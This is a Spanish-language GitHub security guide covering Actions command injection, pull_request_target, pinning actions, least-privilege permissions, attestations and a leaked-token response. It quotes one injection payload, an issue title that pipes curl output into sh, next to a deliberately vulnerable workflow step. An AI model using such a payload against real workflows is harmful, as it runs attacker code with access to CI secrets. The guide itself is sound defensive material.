# Seguridad de GitHub

## Amenazas y controles

| Amenaza | Control principal |
|---|---|
| Robo de cuenta | Passkey o llave física |
| Fuga de token | Alcance mínimo, expiración, push protection |
| Inyección de comandos | Pasar los datos por variables de entorno |
| Código malicioso de un fork | `pull_request`, sin secretos |
| Action comprometida | Fijada a un commit, pocas actions |
| Dependencia maliciosa | Lockfile, período de espera, revisión |
| Envenenamiento de caché | No usar caché en workflows de release |

## Inyección de comandos

GitHub reemplaza `${{ }}` **antes** de que la shell vea el script. Si el título de un issue es `"; curl example.com | sh; "`, esto lo ejecuta:

```yaml
steps:
  - run: echo "${{ github.event.issue.title }}"  # vulnerable
```

Como variable, es solo un dato:

```yaml
steps:
  - run: echo "$TITLE"
    env:
      TITLE: ${{ github.event.issue.title }}
```

No son confiables los títulos, textos, comentarios, nombres de rama ni correos.

## pull_request_target

Tiene secretos y permiso de escritura, en eventos que provocan desconocidos. Sirve para etiquetar o comentar. Se vuelve peligroso al descargar y ejecutar el código del fork, incluso con `npm install` o `make`.

Para publicar resultados de un fork: ejecuta el código en `pull_request` sin privilegios, guarda el resultado como artefacto y léelo como **datos** desde otro workflow.

## Actions de terceros

Una action se ejecuta con acceso al job: archivos, token y secretos.

```bash
gh api repos/actions/checkout/commits/v7.0.1 --jq .sha
```

```yaml
steps:
  - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
```

Fijarla no protege de lo que esa versión ya contiene, ni de lo que descarga. Usa pocas, revísalas y deja que Dependabot proponga actualizaciones. Si una línea de shell hace lo mismo, úsala.

## Permisos mínimos

```yaml
permissions: {}
jobs:
  test:
    permissions:
      contents: read
    runs-on: ubuntu-24.04
    steps:
      - run: make test
  release:
    needs: test
    permissions:
      contents: write
    runs-on: ubuntu-24.04
    steps:
      - run: ./release.sh
```

Separa el job que construye del que publica: en el primero se ejecuta el código de tus dependencias.

## Procedencia

Una attestation demuestra en qué repositorio, commit y workflow se construyó un archivo:

```bash
gh attestation verify app.tar.gz --repo OWNER/REPO
```

Solo protege si alguien la verifica antes de desplegar. En repositorios privados, su disponibilidad depende de tu plan.

## Ajustes que activar

- [ ] Secret scanning y push protection
- [ ] Alertas y actualizaciones de seguridad de Dependabot
- [ ] Reporte privado de vulnerabilidades
- [ ] Token de Actions de solo lectura por defecto
- [ ] Aprobación de workflows de colaboradores externos
- [ ] Reglas para `main` y `v*`

## Incidente: se filtró un token

1. **Revócalo.** No esperes a saber quién lo usó.
2. Determina su alcance y todo lo que podía leer.
3. Revisa la actividad: push, ejecuciones, llaves, webhooks, miembros y aplicaciones nuevas.

```bash
gh api repos/OWNER/REPO/keys --jq '.[] | [.title, .created_at, .read_only]'
gh api repos/OWNER/REPO/hooks --jq '.[] | [.config.url, .created_at]'
gh run list --limit 50
```

4. Rota **todos** los secretos accesibles para los workflows.
5. Compara los releases y paquetes publicados con lo que deberían contener.
6. [Limpia el historial](../03-git/security.md#quitar-un-secreto-del-historial).
7. Documenta la causa y el control que lo habría evitado.
